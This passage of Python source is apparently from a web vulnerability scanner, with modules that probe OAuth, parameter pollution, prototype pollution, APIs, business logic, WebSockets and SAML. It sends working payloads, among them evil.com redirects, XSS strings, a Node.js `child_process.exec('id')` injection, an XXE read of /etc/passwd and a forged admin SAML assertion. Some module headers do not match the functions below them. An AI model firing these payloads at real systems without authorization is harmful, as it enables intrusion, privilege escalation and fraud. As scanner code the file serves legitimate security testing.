    # Cleanup checkpoint on success
    if CHECKPOINT_FILE and os.path.exists(CHECKPOINT_FILE):
        try: os.remove(CHECKPOINT_FILE); vlog("Checkpoint cleaned up")
        except Exception: pass

# ═══════════════════════════════════════════════════════════════
#  MODULE 34 — OAuth 2.0 Misconfiguration
# ═══════════════════════════════════════════════════════════════
def oauth2_scan(url):
    if _module_skip("oauth2"): return
    section("MODULE 34 — OAuth 2.0 Misconfiguration","🔑")
    parsed = urlparse(url)
    base = f"{parsed.scheme}://{parsed.netloc}"

    # Common OAuth endpoints
    oauth_endpoints = [
        "/oauth/authorize", "/oauth2/authorize", "/auth/authorize",
        "/connect/authorize", "/.well-known/oauth-authorization-server",
        "/.well-known/openid-configuration", "/oauth/token",
        "/oauth2/token", "/auth/token", "/login/oauth/authorize",
    ]

    found_endpoints = []
    for ep in oauth_endpoints:
        try:
            r = rget(base + ep, allow_redirects=False)
            if r.status_code not in (404, 410):
                found_endpoints.append(ep)
                vlog(f"OAuth endpoint found: {ep} → HTTP {r.status_code}")
        except Exception:
            pass

    if not found_endpoints:
        info("No OAuth endpoints detected")
        _module_done("oauth2"); return

    good(f"OAuth endpoints found: {found_endpoints}")

    # Test 1: Missing state parameter (CSRF on OAuth)
    for ep in found_endpoints[:3]:
        test_url = base + ep + "?response_type=code&client_id=test&redirect_uri=" + quote(base + "/callback")
        try:
            r = rget(test_url, allow_redirects=False)
            # If no state required and redirect goes through → CSRF possible
            if r.status_code in (200, 302) and "state" not in r.text.lower() and "error" not in r.text.lower():
                _add("OAuth Missing State Parameter (CSRF Risk)", "High",
                     "oauth2", test_url, "A07:2021", "CWE-352",
                     "OAuth 2.0 flow has no state parameter check → CSRF attack possible on authorization.",
                     f"Endpoint: {ep} responded without requiring 'state' parameter",
                     7.4, "Authorization endpoint missing state validation")
        except Exception:
            pass

    # Test 2: Open redirect in redirect_uri
    evil_redirects = [
        "https://evil.com", "https://evil.com/callback",
        "//evil.com", "https://target.evil.com",
        base + ".evil.com", "javascript:alert(1)",
    ]
    for ep in found_endpoints[:2]:
        for evil in evil_redirects[:3]:
            test_url = (base + ep +
                f"?response_type=code&client_id=test&redirect_uri={quote(evil)}&state=abc")
            try:
                r = rget(test_url, allow_redirects=False)
                loc = r.headers.get("Location","")
                if "evil.com" in loc or ("evil" in loc and r.status_code in (301,302,303,307,308)):
                    _add("OAuth Open Redirect in redirect_uri", "Critical",
                         "oauth2", test_url, "A07:2021", "CWE-601",
                         "OAuth authorization redirects to attacker-controlled domain → token/code theft.",
                         f"redirect_uri={evil} → Location: {loc}",
                         9.1, f"Test redirect_uri: {evil}")
                    break
            except Exception:
                pass

    # Test 3: Implicit flow token in URL (fragment leak)
    for ep in found_endpoints[:2]:
        test_url = (base + ep +
            f"?response_type=token&client_id=test&redirect_uri={quote(base+'/callback')}&state=xyz")
        try:
            r = rget(test_url, allow_redirects=False)
            loc = r.headers.get("Location","")
            if "access_token=" in loc or "#" in loc:
                _add("OAuth Implicit Flow Token in URL", "High",
                     "oauth2", test_url, "A07:2021", "CWE-200",
                     "OAuth implicit flow exposes access_token in URL fragment → Referer leakage, history exposure.",
                     f"response_type=token → Location contains token fragment",
                     7.5, "Use authorization code flow with PKCE instead")
        except Exception:
            pass

    # Test 4: Authorization code reuse
    for ep in found_endpoints[:1]:
        for _ in range(2):
            test_url = (base + ep +
                f"?response_type=code&client_id=test&redirect_uri={quote(base+'/callback')}&state=test123")
            try:
                r1 = rget(test_url, allow_redirects=False)
                r2 = rget(test_url, allow_redirects=False)
                if (r1.status_code == r2.status_code and
                        r1.headers.get("Location","") == r2.headers.get("Location","") and
                        r1.status_code in (200,302)):
                    _add("OAuth Potential Code Reuse (Deterministic Response)", "Medium",
                         "oauth2", test_url, "A07:2021", "CWE-294",
                         "OAuth endpoint returns identical response for repeated requests → possible code reuse.",
                         "Same code/redirect returned for two identical requests",
                         5.3, "Ensure one-time-use authorization codes")
            except Exception:
                pass

    _module_done("oauth2")


# ═══════════════════════════════════════════════════════════════
#  MODULE 35 — HTTP Parameter Pollution (HPP)
# ═══════════════════════════════════════════════════════════════
def hpp_scan(url):
    if _module_skip("hpp"): return
    section("MODULE 35 — HTTP Parameter Pollution","🌊")

    # Common parameters to pollute
    test_params = ["id", "user", "uid", "page", "action", "redirect",
                   "url", "file", "path", "type", "name", "q", "search",
                   "order", "sort", "category", "product", "item"]

    # GET HPP: duplicate param with different values
    for param in test_params[:8]:
        # Send ?param=1&param=2 — backend/WAF may take different values
        dup_url = f"{url}?{param}=SAFE_VALUE&{param}=<script>alert(1)</script>"
        try:
            r = rget(dup_url)
            body = r.text[:3000]
            # Check if XSS payload reflected (WAF bypass via HPP)
            if "<script>alert(1)</script>" in body or "alert(1)" in body:
                _add("HTTP Parameter Pollution — XSS WAF Bypass", "High",
                     "hpp", dup_url, "A03:2021", "CWE-235",
                     "Duplicate parameters bypass WAF; malicious value reflected in response.",
                     f"?{param}=SAFE&{param}=<script>alert(1)</script> → XSS payload reflected",
                     7.2, f"Duplicate param '{param}' reflected")
            # Check if second value used (server takes last)
            elif "SAFE_VALUE" not in body and param in body:
                vlog(f"HPP potential: {param} duplicate may be processed differently")
        except Exception:
            pass

    # POST HPP: inject extra param in body
    post_targets = []
    try:
        r = rget(url)
        if BS4:
            soup = BeautifulSoup(r.text, "html.parser")
            for form in soup.find_all("form")[:3]:
                action = form.get("action","")
                form_url = urljoin(url, action) if action else url
                fields = {inp.get("name","field"): "test" for inp in form.find_all("input")
                          if inp.get("name") and inp.get("type","text") not in ("submit","button","hidden","file")}
                if fields:
                    post_targets.append((form_url, fields))
    except Exception:
        pass

    for form_url, fields in post_targets[:2]:
        for param in list(fields.keys())[:2]:
            # Send param twice in POST body
            payload_body = "&".join(f"{k}={v}" for k,v in fields.items())
            payload_body += f"&{param}=INJECTED_HPP"
            try:
                r = rpost(form_url, data=payload_body,
                          headers={"Content-Type":"application/x-www-form-urlencoded"})
                if "INJECTED_HPP" in r.text:
                    _add("HTTP Parameter Pollution — POST Duplicate Reflected", "Medium",
                         "hpp", form_url, "A03:2021", "CWE-235",
                         "POST body duplicate parameter injected value reflected in response.",
                         f"param=original&param=INJECTED_HPP → 'INJECTED_HPP' in response",
                         5.4, f"Form: {form_url}, param: {param}")
            except Exception:
                pass

    # HPP in path-based params: /app/item/1/item/2
    parsed = urlparse(url)
    path_parts = [p for p in parsed.path.split("/") if p]
    if path_parts:
        dup_path = url.rstrip("/") + "/" + path_parts[-1] + "_HPP_TEST"
        try:
            r = rget(dup_path)
            if "HPP_TEST" in r.text:
                _add("HTTP Parameter Pollution — Path Segment Reflected", "Medium",
                     "hpp", dup_path, "A03:2021", "CWE-235",
                     "Path segment pollution reflected in response body.",
                     f"Path: {dup_path} → reflected in response",
                     4.3, "Path-based HPP")
        except Exception:
            pass

    _module_done("hpp")


# ═══════════════════════════════════════════════════════════════
#  MODULE 36 — Web Cache Poisoning
# ═══════════════════════════════════════════════════════════════
def prototype_pollution_scan(url):
    if _module_skip("proto_poll"): return
    section("MODULE 37 — Prototype Pollution","⚗️")

    # Payloads for prototype pollution
    pp_params = [
        "__proto__[polluted]=webscanpro_pp_test",
        "constructor[prototype][polluted]=webscanpro_pp_test",
        "__proto__.polluted=webscanpro_pp_test",
        "constructor.prototype.polluted=webscanpro_pp_test",
        "__proto__[status]=500",
        "__proto__[outputFunctionName]=x;process.mainModule.require('child_process').exec('id');x",
    ]

    marker = "webscanpro_pp_test"

    # GET query string pollution
    for payload in pp_params[:4]:
        test_url = f"{url}?{payload}"
        try:
            r = rget(test_url)
            body = r.text[:5000]
            if marker in body:
                _add("Prototype Pollution — GET Reflected", "High",
                     "proto_poll", test_url, "A03:2021", "CWE-1321",
                     "__proto__ or constructor.prototype pollution via query string reflected in response. "
                     "May allow property injection, privilege escalation, or RCE in Node.js apps.",
                     f"?{payload} → '{marker}' reflected in response",
                     8.1, f"Payload: {payload}")
            # Detect server error indicating deep object merge
            if r.status_code == 500 and "__proto__[status]=500" in payload:
                _add("Prototype Pollution — Server Error Induced (status=500)", "High",
                     "proto_poll", test_url, "A03:2021", "CWE-1321",
                     "__proto__[status]=500 caused HTTP 500 → server uses polluted prototype property "
                     "in response construction (deep merge vulnerability confirmed).",
                     f"?__proto__[status]=500 → HTTP 500 response",
                     7.5, "Status property pollution induced 500")
        except Exception:
            pass

    # POST JSON body pollution
    json_payloads = [
        '{"__proto__":{"polluted":"' + marker + '"}}',
        '{"constructor":{"prototype":{"polluted":"' + marker + '"}}}',
        '{"__proto__":{"isAdmin":true}}',
        '{"__proto__":{"role":"admin"}}',
    ]
    for jp in json_payloads:
        try:
            r = rpost(url, data=jp, headers={"Content-Type":"application/json"})
            body = r.text[:5000]
            if marker in body:
                _add("Prototype Pollution — POST JSON Body Reflected", "High",
                     "proto_poll", url, "A03:2021", "CWE-1321",
                     "Prototype pollution payload in POST JSON body reflected → deep merge of untrusted "
                     "object possible in server-side JavaScript.",
                     f"POST body: {jp[:80]}... → '{marker}' in response",
                     8.1, "JSON prototype pollution reflected")
            # Check for privilege escalation response indicators
            resp_low = r.text.lower()
            if any(x in resp_low for x in ['"isadmin":true','role":"admin','"admin":true']):
                _add("Prototype Pollution — Privilege Escalation Response", "Critical",
                     "proto_poll", url, "A03:2021", "CWE-1321",
                     "Prototype pollution payload caused admin/privileged property in server response "
                     "→ privilege escalation via prototype chain injection.",
                     f"POST {jp[:60]}... → response contains admin/isAdmin=true",
                     9.8, "Priv esc via prototype pollution")
        except Exception:
            pass

    # URL fragment pollution (client-side, check for reflection)
    fragment_test = url + "#__proto__[src]=javascript:alert(1)"
    try:
        r = rget(fragment_test)
        if "javascript:alert(1)" in r.text:
            _add("Prototype Pollution — URL Fragment Reflected (Client-Side)", "Medium",
                 "proto_poll", fragment_test, "A03:2021", "CWE-1321",
                 "URL fragment prototype pollution payload reflected server-side (unusual). "
                 "Client-side prototype pollution may still apply.",
                 f"Fragment payload reflected in server response",
                 5.4, "Fragment-based PP")
    except Exception:
        pass

    _module_done("proto_poll")


# ═══════════════════════════════════════════════════════════════
#  MODULE 38 — Insecure Deserialization
# ═══════════════════════════════════════════════════════════════
def api_security_scan(url):
    if _module_skip("api_sec"): return
    section("MODULE 39 — API Security","🔌")

    parsed = urlparse(url)
    base = f"{parsed.scheme}://{parsed.netloc}"

    # API version discovery
    api_versions = [
        "/api/v1", "/api/v2", "/api/v3", "/api/v0", "/api/beta",
        "/api/latest", "/api", "/v1", "/v2", "/v3",
        "/api/v1/users", "/api/v2/users", "/api/v1/admin",
    ]
    found_api = []
    for ep in api_versions:
        try:
            r = rget(base + ep)
            ct = r.headers.get("Content-Type","")
            if r.status_code not in (404, 410) and ("json" in ct or r.status_code in (200,401,403)):
                found_api.append(ep)
                vlog(f"API endpoint: {ep} → {r.status_code}")
        except Exception:
            pass

    if not found_api:
        info("No API versioned endpoints found")
        _module_done("api_sec"); return

    good(f"API endpoints found: {found_api[:6]}")

    # API version bypass: older versions may lack auth
    for ep in found_api[:6]:
        try:
            r = rget(base + ep)
            if r.status_code == 200:
                body = r.text[:3000].lower()
                # Check for excessive data exposure
                sensitive_fields = ["password","passwd","secret","token","api_key",
                                    "apikey","private_key","credit_card","ssn","dob",
                                    "social_security","auth_token","access_token",
                                    "refresh_token","private","hash","salt"]
                leaked = [f for f in sensitive_fields if f in body]
                if leaked:
                    _add("API Excessive Data Exposure", "High",
                         "api_sec", base+ep, "A01:2021", "CWE-213",
                         "API endpoint returns sensitive fields that should not be exposed to clients. "
                         "Filtering should occur server-side, not client-side.",
                         f"GET {ep} → response contains: {leaked}",
                         7.5, f"Sensitive fields in API response: {leaked}")
        except Exception:
            pass

    # Mass Assignment: inject extra privileged fields
    mass_assign_payloads = [
        {"isAdmin": True, "role": "admin"},
        {"admin": True, "is_admin": 1},
        {"role": "superuser", "permissions": ["admin","write","delete"]},
        {"_isAdmin": True, "user_level": 0},
        {"account_type": "premium", "subscription": "unlimited"},
    ]
    for ep in found_api[:3]:
        for payload in mass_assign_payloads[:3]:
            try:
                r = rpost(base + ep, json=payload)
                body = r.text.lower()
                # Detect if privileged field accepted
                for k, v in payload.items():
                    if str(v).lower() in body or k in body:
                        resp_data = {}
                        try: resp_data = r.json()
                        except Exception: pass
                        if isinstance(resp_data, dict) and resp_data.get(k) == v:
                            _add("Mass Assignment — Privileged Field Accepted", "Critical",
                                 "api_sec", base+ep, "A01:2021", "CWE-915",
                                 f"API accepted and reflected privileged field '{k}={v}' in response → "
                                 "attacker can escalate privileges by injecting extra fields in POST body.",
                                 f"POST {ep} with {payload} → response: {k}={v}",
                                 9.1, f"Field '{k}={v}' mass-assigned")
                            break
            except Exception:
                pass

    # HTTP Method Override (bypass DELETE/PUT restrictions)
    method_override_hdrs = [
        ("X-HTTP-Method-Override", "DELETE"),
        ("X-HTTP-Method", "DELETE"),
        ("X-Method-Override", "DELETE"),
        ("_method", "DELETE"),
    ]
    for ep in found_api[:2]:
        for hdr_name, hdr_val in method_override_hdrs:
            try:
                if hdr_name == "_method":
                    r = rpost(base + ep + f"?_method={hdr_val}")
                else:
                    r = rpost(base + ep, headers={hdr_name: hdr_val})
                if r.status_code not in (404, 405, 501):
                    _add(f"HTTP Method Override via {hdr_name}", "High",
                         "api_sec", base+ep, "A05:2021", "CWE-650",
                         f"Server accepts '{hdr_name}: {hdr_val}' to override POST → "
                         "unauthorized DELETE/PUT via method override header.",
                         f"POST with {hdr_name}:{hdr_val} → HTTP {r.status_code} (not 405/501)",
                         7.5, f"Method override: {hdr_name}")
            except Exception:
                pass

    # BOLA/IDOR in API: test sequential IDs on API endpoints
    id_patterns = ["/api/v1/users/", "/api/v1/orders/", "/api/v1/accounts/",
                   "/api/users/", "/api/orders/", "/api/items/"]
    for pattern in id_patterns:
        for id_val in ["1", "2", "0", "admin", "me"]:
            test_url = base + pattern + id_val
            try:
                r = rget(test_url)
                if r.status_code == 200:
                    body = r.text[:2000].lower()
                    if any(x in body for x in ["email","username","user_id","id","name"]):
                        _add("API BOLA/IDOR — Object Access Without Authorization", "Critical",
                             "api_sec", test_url, "A01:2021", "CWE-639",
                             "API endpoint returns user/object data without enforcing ownership check → "
                             "Broken Object Level Authorization (BOLA/IDOR).",
                             f"GET {pattern}{id_val} → HTTP 200 with user data",
                             9.1, f"Unauthenticated API BOLA: {pattern}{id_val}")
            except Exception:
                pass

    _module_done("api_sec")


# ═══════════════════════════════════════════════════════════════
#  MODULE 40 — Business Logic Flaws
# ═══════════════════════════════════════════════════════════════
def business_logic_scan(url):
    if _module_skip("biz_logic"): return
    section("MODULE 40 — Business Logic Flaws","🏦")

    parsed = urlparse(url)
    base = f"{parsed.scheme}://{parsed.netloc}"

    # Find forms for business logic testing
    forms_data = []
    try:
        r = rget(url)
        if BS4:
            soup = BeautifulSoup(r.text, "html.parser")
            for form in soup.find_all("form")[:5]:
                action = form.get("action","")
                method = form.get("method","get").lower()
                form_url = urljoin(url, action) if action else url
                fields = {}
                for inp in form.find_all(["input","select","textarea"]):
                    n = inp.get("name","")
                    t = inp.get("type","text")
                    v = inp.get("value","")
                    if n:
                        fields[n] = v or "test"
                if fields:
                    forms_data.append((form_url, method, fields))
    except Exception:
        pass

    # Common e-commerce/business API endpoints
    business_endpoints = [
        ("/cart", "cart"), ("/checkout", "checkout"), ("/order", "order"),
        ("/purchase", "purchase"), ("/payment", "payment"), ("/coupon", "coupon"),
        ("/discount", "discount"), ("/transfer", "transfer"), ("/withdraw", "withdraw"),
        ("/apply-coupon", "coupon"), ("/redeem", "redeem"), ("/vote", "vote"),
        ("/like", "like"), ("/api/cart", "cart"), ("/api/order", "order"),
        ("/api/checkout", "checkout"), ("/api/coupon", "coupon"),
    ]

    # Test 1: Negative quantity / negative price
    neg_payloads = [
        {"quantity": -1}, {"qty": -1}, {"amount": -1},
        {"quantity": -999}, {"price": -1}, {"count": -1},
        {"quantity": 0}, {"amount": 0}, {"price": 0},
        {"quantity": 999999}, {"amount": 999999},
    ]
    for ep, ep_type in business_endpoints[:8]:
        ep_url = base + ep
        for neg_p in neg_payloads[:4]:
            try:
                r_post = rpost(ep_url, json=neg_p)
                r_get  = rget(ep_url + "?" + urlencode(neg_p))
                for r in [r_post, r_get]:
                    body = r.text.lower()
                    if r.status_code == 200 and any(
                        x in body for x in ["success","added","total","cart","order","ok"]):
                        param = list(neg_p.keys())[0]
                        val   = list(neg_p.values())[0]
                        if val < 0:
                            _add(f"Business Logic — Negative {param.capitalize()} Accepted", "High",
                                 "biz_logic", ep_url, "A04:2021", "CWE-840",
                                 f"Application accepted {param}={val} without validation → "
                                 "attacker can manipulate totals, get refunds, or earn credits.",
                                 f"POST/GET {ep} with {param}={val} → 200 success response",
                                 7.5, f"Negative {param} at {ep}")
                        elif val == 0:
                            _add(f"Business Logic — Zero {param.capitalize()} Accepted", "Medium",
                                 "biz_logic", ep_url, "A04:2021", "CWE-840",
                                 f"Application accepted {param}=0 without rejection → "
                                 "free item or zero-cost transaction possible.",
                                 f"{ep} accepted {param}=0 with success response",
                                 5.4, f"Zero {param} at {ep}")
            except Exception:
                pass

    # Test 2: Coupon/discount reuse
    coupon_codes = ["SAVE10","FREE","DISCOUNT","COUPON","TEST","ADMIN",
                    "PROMO","SALE","GIFT","WELCOME","100OFF","FREESHIP"]
    coupon_eps = [ep for ep, t in business_endpoints if t == "coupon"]
    for c_ep in (coupon_eps or ["/coupon","/apply-coupon"])[:2]:
        c_url = base + c_ep
        for code in coupon_codes[:5]:
            try:
                r1 = rpost(c_url, json={"coupon": code, "code": code})
                r2 = rpost(c_url, json={"coupon": code, "code": code})
                if r1.status_code == 200 and r2.status_code == 200:
                    body1, body2 = r1.text.lower(), r2.text.lower()
                    success_sigs = ["applied","valid","discount","success","saved","percent"]
                    if any(s in body1 for s in success_sigs) and any(s in body2 for s in success_sigs):
                        _add("Business Logic — Coupon Code Reuse", "Medium",
                             "biz_logic", c_url, "A04:2021", "CWE-840",
                             f"Coupon code '{code}' accepted multiple times without single-use enforcement → "
                             "attacker can apply same discount repeatedly.",
                             f"POST {c_ep} code={code} accepted twice with success response",
                             5.4, f"Coupon reuse: {code}")
            except Exception:
                pass

    # Test 3: Workflow step bypass (skip step N, go directly to step N+2)
    workflow_steps = [
        ("/checkout/step1", "/checkout/step3"),
        ("/checkout/shipping", "/checkout/payment"),
        ("/checkout/payment", "/checkout/confirm"),
        ("/order/step1", "/order/confirm"),
        ("/wizard/step1", "/wizard/step3"),
        ("/register/step1", "/register/complete"),
    ]
    for step_a, step_b in workflow_steps:
        try:
            # Try to access final step without visiting intermediate step
            r = rget(base + step_b)
            if r.status_code == 200 and len(r.text) > 500:
                body = r.text.lower()
                if any(x in body for x in ["confirm","complete","success","order","payment","finish"]):
                    _add("Business Logic — Workflow Step Bypass", "High",
                         "biz_logic", base+step_b, "A04:2021", "CWE-840",
                         "Final workflow step accessible without completing prerequisite steps → "
                         "attacker can bypass payment, shipping, or verification steps.",
                         f"Direct GET to {step_b} returned 200 with completion content",
                         7.5, f"Workflow bypass: skip to {step_b}")
        except Exception:
            pass

    # Test 4: Race condition on limited resources (concurrent requests)
    race_endpoints = [("/api/redeem", "redeem"), ("/api/vote", "vote"),
                      ("/api/claim", "claim"), ("/api/transfer", "transfer")]
    for ep, ep_type in race_endpoints:
        ep_url = base + ep
        try:
            payload = {"action": ep_type, "amount": 1}
            results = []
            with ThreadPoolExecutor(max_workers=10) as ex:
                futs = [ex.submit(rpost, ep_url, json=payload) for _ in range(10)]
                for f in as_completed(futs):
                    try:
                        resp = f.result()
                        if resp.status_code == 200:
                            results.append(resp.text.lower())
                    except Exception:
                        pass
            success_count = sum(1 for r in results
                                if any(x in r for x in ["success","ok","done","complete"]))
            if success_count > 1:
                _add(f"Business Logic — Race Condition on {ep_type.capitalize()}", "High",
                     "biz_logic", ep_url, "A04:2021", "CWE-362",
                     f"10 concurrent {ep_type} requests → {success_count} succeeded. "
                     "Race condition allows multiple claims/transfers of limited resources.",
                     f"10 concurrent POSTs to {ep} → {success_count} HTTP 200 success responses",
                     7.5, f"Race condition: {success_count}/10 succeeded")
        except Exception:
            pass

    # Test 5: Price tampering via POST parameter manipulation
    price_params = ["price","total","amount","cost","subtotal","unit_price","item_price"]
    for form_url, method, fields in forms_data[:3]:
        for pp in price_params:
            if pp in fields:
                tampered = dict(fields)
                tampered[pp] = "0.01"
                try:
                    r = rpost(form_url, data=tampered) if method == "post" else rget(
                        form_url + "?" + urlencode(tampered))
                    body = r.text.lower()
                    if r.status_code == 200 and any(
                        x in body for x in ["success","order","confirm","payment","checkout"]):
                        _add("Business Logic — Price Parameter Tampering", "Critical",
                             "biz_logic", form_url, "A04:2021", "CWE-840",
                             f"Modifying POST parameter '{pp}=0.01' resulted in successful transaction → "
                             "client-side price trusted by server, allowing purchase at manipulated price.",
                             f"POST {form_url} with {pp}=0.01 → success response",
                             9.1, f"Price tamper: {pp}=0.01 accepted")
                except Exception:
                    pass

    _module_done("biz_logic")


# ═══════════════════════════════════════════════════════════════
#  MODULE 41 — WebSocket Security
# ═══════════════════════════════════════════════════════════════
def websocket_scan(url):
    if _module_skip("websocket"): return
    section("MODULE 41 — WebSocket Security","🔌")
    parsed  = urlparse(url)
    base    = f"{parsed.scheme}://{parsed.netloc}"
    ws_base = f"ws://{parsed.netloc}"
    wss_base= f"wss://{parsed.netloc}"

    # Common WebSocket upgrade endpoints
    ws_paths = ["/ws", "/websocket", "/socket", "/socket.io/",
                "/ws/chat", "/ws/feed", "/ws/live", "/api/ws",
                "/realtime", "/hub", "/signalr/connect",
                "/sockjs/websocket", "/stomp", "/mqtt"]

    found_ws = []
    for path in ws_paths:
        ep = base + path
        try:
            r = rget(ep, headers={
                "Upgrade": "websocket",
                "Connection": "Upgrade",
                "Sec-WebSocket-Key": _b64.b64encode(os.urandom(16)).decode(),
                "Sec-WebSocket-Version": "13",
            }, allow_redirects=False)
            # 101 = WebSocket upgrade accepted
            if r.status_code == 101:
                found_ws.append(path)
                good(f"WebSocket endpoint (101 Upgrade): {path}")
            elif r.status_code not in (404, 410):
                vlog(f"WebSocket candidate {path} → HTTP {r.status_code}")
                found_ws.append(path)
        except Exception:
            pass

    if not found_ws:
        # Scan page source for ws:// / wss:// references
        try:
            r = rget(url)
            ws_refs = re.findall(r'wss?://[^\s\'"<>]+', r.text)
            if ws_refs:
                for ref in ws_refs[:5]:
                    good(f"WebSocket URL in page source: {ref}")
                    found_ws.append(ref)
        except Exception:
            pass

    if not found_ws:
        info("No WebSocket endpoints detected")
        _module_done("websocket"); return

    for path in found_ws[:4]:
        ep_url = path if path.startswith("ws") else base + path

        # Test 1: ws:// (unencrypted) instead of wss://
        if ep_url.startswith("http://") or not ep_url.startswith("wss"):
            _add("WebSocket Unencrypted (ws://)", "High",
                 "websocket", ep_url, "A02:2021", "CWE-319",
                 "WebSocket connection uses ws:// (plain text) instead of wss:// → "
                 "data transmitted unencrypted; eavesdropping and MITM attacks possible.",
                 f"Endpoint uses ws:// (unencrypted): {ep_url}",
                 7.5, "Use wss:// exclusively")

        # Test 2: Missing Origin validation (CSWSH)
        evil_origins = ["https://evil.com", "null", "https://attacker.example.com"]
        for evil_origin in evil_origins[:2]:
            try:
                r = rget(base + path if not path.startswith("ws") else url,
                         headers={
                             "Upgrade": "websocket",
                             "Connection": "Upgrade",
                             "Origin": evil_origin,
                             "Sec-WebSocket-Key": _b64.b64encode(os.urandom(16)).decode(),
                             "Sec-WebSocket-Version": "13",
                         }, allow_redirects=False)
                if r.status_code in (101, 200):
                    _add("WebSocket Missing Origin Validation (CSWSH)", "High",
                         "websocket", ep_url, "A07:2021", "CWE-346",
                         f"WebSocket upgrade accepted from arbitrary origin '{evil_origin}' → "
                         "Cross-Site WebSocket Hijacking (CSWSH) attack possible.",
                         f"WS upgrade with Origin: {evil_origin} → HTTP {r.status_code}",
                         8.1, f"Evil origin accepted: {evil_origin}")
                    break
            except Exception:
                pass

        # Test 3: Unauthenticated access (no cookie/auth required)
        try:
            # Try without session cookies
            r = rget(base + path if not path.startswith("ws") else url,
                     headers={
                         "Upgrade": "websocket",
                         "Connection": "Upgrade",
                         "Sec-WebSocket-Key": _b64.b64encode(os.urandom(16)).decode(),
                         "Sec-WebSocket-Version": "13",
                     }, allow_redirects=False)
            if r.status_code == 101:
                _add("WebSocket Unauthenticated Access", "High",
                     "websocket", ep_url, "A07:2021", "CWE-306",
                     "WebSocket endpoint accepts connections without authentication → "
                     "unauthenticated clients can subscribe to data streams.",
                     f"WS upgrade without credentials → 101 Switching Protocols",
                     7.5, f"No auth required on WS endpoint: {path}")
        except Exception:
            pass

    _module_done("websocket")


# ═══════════════════════════════════════════════════════════════
#  MODULE 42 — SAML Misconfiguration
# ═══════════════════════════════════════════════════════════════
def saml_scan(url):
    if _module_skip("saml"): return
    section("MODULE 42 — SAML Misconfiguration","🎫")
    parsed = urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"

    saml_endpoints = [
        "/saml", "/saml/sso", "/saml/acs", "/saml/metadata",
        "/auth/saml", "/sso/saml", "/sso", "/Shibboleth.sso",
        "/saml2/sso", "/saml2/acs", "/saml2/metadata",
        "/adfs/ls", "/adfs/services/trust",
        "/simplesaml/saml2/idp/SSOService.php",
        "/wsFed", "/fed/auth", "/trust/mex",
    ]

    found_eps = []
    for ep in saml_endpoints:
        try:
            r = rget(base + ep, allow_redirects=False)
            if r.status_code not in (404, 410):
                found_eps.append(ep)
                vlog(f"SAML endpoint: {ep} → {r.status_code}")
        except Exception:
            pass

    if not found_eps:
        info("No SAML endpoints detected")
        _module_done("saml"); return

    good(f"SAML endpoints: {found_eps}")

    for ep in found_eps[:3]:
        ep_url = base + ep

        # Test 1: XXE in SAML assertion
        xxe_saml = '''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">
    <saml:AttributeStatement>
      <saml:Attribute Name="username">
        <saml:AttributeValue>&xxe;</saml:AttributeValue>
      </saml:Attribute>
    </saml:AttributeStatement>
  </saml:Assertion>
</samlp:Response>'''
        xxe_b64 = _b64.b64encode(xxe_saml.encode()).decode()
        try:
            r = rpost(ep_url, data={"SAMLResponse": xxe_b64})
            body = r.text
            if any(x in body for x in ["root:x:", "daemon:", "/bin/bash", "etc/passwd"]):
                _add("SAML XXE — /etc/passwd Read", "Critical",
                     "saml", ep_url, "A04:2021", "CWE-611",
                     "XXE injection in SAML assertion successfully read /etc/passwd → "
                     "arbitrary file read via XML External Entity in SAML processing.",
                     f"POST SAMLResponse with XXE entity → /etc/passwd content in response",
                     9.8, "SAML XXE confirmed — /etc/passwd returned")
            elif "error" not in body.lower() and r.status_code == 200:
                _add("SAML XXE — Possible (No Error)", "High",
                     "saml", ep_url, "A04:2021", "CWE-611",
                     "SAML endpoint processed XXE-injected assertion without error → "
                     "XML parser may be vulnerable; file read requires blind exfiltration.",
                     f"POST SAMLResponse with XXE → HTTP 200, no parser error",
                     7.5, "SAML XXE no-error response")
        except Exception:
            pass

        # Test 2: Signature wrapping (inject extra assertion alongside valid sig)
        wrap_saml = '''<?xml version="1.0"?>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_injected">
    <saml:Subject><saml:NameID>admin@target.com</saml:NameID></saml:Subject>
    <saml:AttributeStatement>
      <saml:Attribute Name="role"><saml:AttributeValue>admin</saml:AttributeValue></saml:Attribute>
    </saml:AttributeStatement>
  </saml:Assertion>
</samlp:Response>'''
        wrap_b64 = _b64.b64encode(wrap_saml.encode()).decode()
        try:
            r = rpost(ep_url, data={"SAMLResponse": wrap_b64})
            body = r.text.lower()
            if any(x in body for x in ["welcome","dashboard","logged in","success","profile"]):
                _add("SAML Signature Wrapping — Auth Bypass", "Critical",
                     "saml", ep_url, "A07:2021", "CWE-347",
                     "SAML endpoint accepted unsigned/wrapped assertion → "
                     "authentication bypass via signature wrapping attack.",
                     f"Injected admin SAML assertion → authenticated response",
                     9.8, "SAML signature wrapping auth bypass")
        except Exception:
            pass

        # Test 3: Unencrypted SAML metadata exposure
        meta_url = base + ep + "/metadata"
        try:
            r = rget(meta_url)
            body = r.text
            if "<EntityDescriptor" in body or "SPSSODescriptor" in body:
                _add("SAML Metadata Exposed", "Medium",
                     "saml", meta_url, "A01:2021", "CWE-200",
                     "SAML metadata endpoint publicly accessible → "
                     "reveals IdP/SP configuration, certificates, and binding URLs.",
                     f"GET {meta_url} → SAML EntityDescriptor in response",
                     5.3, "SAML metadata publicly accessible")
                # Check for unencrypted assertion requirement
                if "WantAssertionsEncrypted" not in body or 'WantAssertionsEncrypted="false"' in body:
                    _add("SAML Assertions Not Required to be Encrypted", "Medium",
                         "saml", meta_url, "A02:2021", "CWE-311",
                         "SAML SP metadata does not require encrypted assertions → "
                         "assertions may be intercepted and read in plain text.",
                         "WantAssertionsEncrypted not set or false in metadata",
                         5.4, "Unencrypted SAML assertions allowed")
        except Exception:
            pass

    _module_done("saml")


# ═══════════════════════════════════════════════════════════════
#  MODULE 43 — 2FA / OTP Bypass
# ═══════════════════════════════════════════════════════════════
def otp_bypass_scan(url):
    if _module_skip("otp_bypass"): return
    section("MODULE 43 — 2FA / OTP Bypass","🔢")
    parsed = urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"

    otp_endpoints = [
        "/2fa", "/2fa/verify", "/otp", "/otp/verify",
        "/mfa", "/mfa/verify", "/auth/2fa", "/auth/otp",
